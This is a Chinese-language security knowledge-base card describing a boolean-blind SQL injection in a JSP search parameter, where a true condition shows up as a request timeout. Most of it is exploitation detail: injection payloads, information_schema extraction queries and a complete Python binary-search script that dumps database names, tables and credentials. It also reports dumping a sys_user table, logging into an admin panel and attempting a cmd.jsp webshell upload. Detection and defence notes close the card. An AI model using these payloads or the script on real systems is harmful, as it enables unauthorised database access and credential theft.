---
id: web-generic-sqli-boolean-blind-true-conditional-timeout-exception-oracle-binary-search
title: 布尔盲注真值条件使结果集过大导致请求超时：把连接异常当布尔 oracle 的双 try/except 二分脚本（sqlmap 无结果场景）
type: scenario
domain: web
path: web/generic/sqli
technique: sqli-boolean-blind-conditional-timeout-exception-oracle
tags:
- sqli
- blind
- boolean
- timeout
- exception-oracle
- binary-search
- python
- mysql
- information-schema
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V920
  verified_at: '2026-11-17T19:32:24+08:00'
  notes: 已对照 8947 原文与 6 张图片核对：order by 18/19 定列数、union 报错、12'or 1=0--+/1=1--+ 的空结果与正常回显(img01/02)、真值条件请求异常 WinError 10060(img03)、手工二分 database() 长度 11、双 try/except 二分脚本逻辑(low=mid+1 表示假、两次异常 high=mid)逐行一致；上传 cmd.jsp 返回存储名 3cf5f187-...(img05) 与 Image-getImage.action 只显示源码不解析(img06) 对应『未成链』说明。MySQL 系语法（database()/information_schema/group_concat/substr/ascii）为按 payload 合理推断。dedup 候选均为 related（最高 cosine 0.9161 的 Oracle decode 卡信号来源不同），非同一链。未验证点：超时成因『结果集过大渲染慢』为按 or 注入语义推断，原文仅记录现象未分析；未复跑脚本。
url: /docs/web/generic/sqli/web-generic-sqli-boolean-blind-true-conditional-timeout-exception-oracle-binary-search/
draft: false
kb_aliases:
- 超时布尔盲注
- 异常 oracle 盲注
- 真值超时假值正常
- 连接异常当 oracle
- sqlmap 盲注不出结果手工脚本
- try except 二分注入
---

## 一句话结论

拼接型 SQL 注入中，条件为真时 WHERE 匹配整表、页面要渲染大量结果导致请求极慢/连接超时，条件为假时快速返回空结果——把「请求异常」当作真、「正常响应」当作假的反向布尔 oracle，用两层 try/except 重试抑制网络抖动的二分脚本，即可稳定逐字符盲注出库名、表名与数据；这类场景 sqlmap 常因 oracle 不是内容/长度差异而跑不出结果。

## 原理

- **注入与列数**：搜索参数 `key` 被直接拼入 SQL（本例 `search.jsp?key=12'` 返回 500、`key=12'--+` 正常），`order by` 逐位二分可确定列数（本例 18 列）；但 `union select 1,...,18` 报错，联合查询不可用，只剩布尔/时间盲注。
- **oracle 的本质**：`12'or 1=0--+` 返回「未搜索出相关结果」，`12'or 1=1--+` 正常返回结果——说明 `or` 之后的表达式真实影响结果集是否为空。把载荷换成 `or ascii(substr((子查询),i,1))<mid--+` 后，条件为真时查询命中整表、页面生成大量搜索结果，耗时超过客户端/中间件容忍度，请求以连接超时/失败告终（本例 Python requests 报 WinError 10060）；条件为假时结果集为空、响应很快。
- **为什么是反向 oracle**：常规布尔盲注用「真→页面有内容、假→无内容」判定；这里「真」反而表现为请求异常/超时，「假」表现为正常响应。sqlmap 默认按响应内容与长度差异建模，遇到这种方向相反且以异常形式出现的 oracle 就无法判定，因此人工脚本必须把判定方向反过来。
- **二分 + 双 try 降噪**：`ascii(substr(...))<mid` 的二分逻辑为：请求正常返回说明条件为假（字符码 ≥ mid），`low=mid+1`；请求异常说明条件为真（字符码 < mid），`high=mid`。由于「异常」也可能是网络抖动造成的误判，对同一请求连续重试两次，两次都异常才认作真，可显著降低注入结果乱码率。
- **判定数据库**：脚本使用 `database()`、`information_schema.tables`、`group_concat(table_name)`、`substr/ascii`，可判定为 MySQL 系语法。

## 触发条件

- 存在拼接型 SQL 注入，且注入点位于 WHERE 条件中可用 `or` 扩展表达式的位置（本例为 JSP 搜索接口的 `key` 参数）。
- 条件为真时服务端返回的结果集显著变大（整表/大量行），页面渲染或查询耗时超过链接超时阈值，导致连接超时/断开；条件为假时结果为空、响应快。若真值只慢但不超时，则退化为「响应时长」布尔 oracle，同样可用。
- 攻击端能区分「连接异常」与「正常响应」；网络不稳定时需按本卡的双重试策略降噪。
- `order by`/`substr`/`ascii` 等未被过滤；本例未发现明显字符过滤。

## 利用步骤

1. 判定注入与闭合：`key=12'` 500、`key=12'--+` 正常；用 `order by N` 二分列数（本例 18），再尝试 `union select`（本例报错不可用）。
2. 手工确认 oracle 方向：先测 `12'or 1=0--+`（空结果、快）与 `12'or 1=1--+`（有结果）；再换成 `12'or length((select database()))=N--+`，观察「真值→请求超时/异常、假值→正常」的规律（本例真值条件触发连接超时，手工二分出库名长度为 11）。
3. 编写二分脚本逐字符提取：`?key=12'or ascii(substr((<子查询>),i,1))<mid--+`；请求正常→假→`low=mid+1`，连续两次异常→真→`high=mid`；字符收敛后取 `(high+low-1)/2`，遇到 `low==high==32`（空格/字符串结束）停止。
4. 把子查询从 `select database()` 扩展到 `group_concat(table_name) from information_schema.tables where table_schema=database()`、列名与数据；本例最终取到 `sys_user` 表的 `ACCOUNT`/`PASSWORD` 并登录后台。

## PoC

最小可复现二分脚本（MySQL，异常=真）：

```python
import requests

url = "http://target/search.jsp"

def dump(content, max_len=200):
    result = ""
    for i in range(1, max_len):
        low, high = 32, 128
        while low < high:
            mid = (low + high) // 2
            sql = f"?key=12'or ascii(substr(({content}),{i},1))<{mid}--+"
            try:
                requests.get(url + sql, timeout=10)   # 正常返回 = 条件为假
                low = mid + 1
            except Exception:
                try:
                    requests.get(url + sql, timeout=10)
                    low = mid + 1                 # 重试成功，按假处理（降噪）
                except Exception:
                    high = mid                    # 两次都异常 = 条件为真
        if low == high == 32:
            break
        result += chr((high + low - 1) // 2)
        print("[*]", result)
    return result

print(dump("select group_concat(table_name) from information_schema.tables where table_schema=database()"))
```

说明：原环境未显式设 `timeout`，靠服务端超时/断连抛异常；显式 `timeout` 只是让超时更快触发，判定方向不变。

## 变体与关联

- **oracle 方向变体**：若环境是真值正常、假值异常（例如假值触发应用错误页），只需把脚本中 `low/high` 的更新方向对调。
- **与标准布尔盲注的区别**：标准流程用内容/长度/状态码差异判定，见 [[web-generic-sqli-boolean-blind-length-substr-intruder]]；本卡的信号是客户端连接超时/异常。
- **以报错为 oracle 的同类思路**：Oracle 除零 `1/0` 走数据库错误当布尔 oracle（[[web-generic-sqli-oracle-case-divzero-error-boolean-oracle]]）、SSTI `1/(条件)` 走 500/200（[[web-python-ssti-jinja2-boolean-error-blind]]）；本卡异常发生在客户端连接层而非服务端错误码。
- **失败后续（未成链）**：拿到后台账号后上传 JSP 附件成功（响应返回存储文件名），但站点通过 `Image-getImage.action?imageName=<文件名>` 以文件包含方式读取附件，JSP 只显示源码不解析；尝试 `../../../../index.jsp` 目录穿越读取源码也失败，getShell 未打通。

## 检测与防御

- **根因修复**：所有 SQL 使用参数化查询/预编译，禁止拼接 `order by`、搜索关键字等参数。
- **降低信号**：搜索接口强制分页与结果条数上限（避免真值条件渲染整表），设置查询与渲染超时；对单参数高频请求限速。
- **检测**：WAF/日志中 `or ascii(substr((select`、`or length((select database()))` 等模式；同一参数短时间内大量 500、超时/断连与正常响应交替；来源 IP 对搜索接口的均匀高频访问。
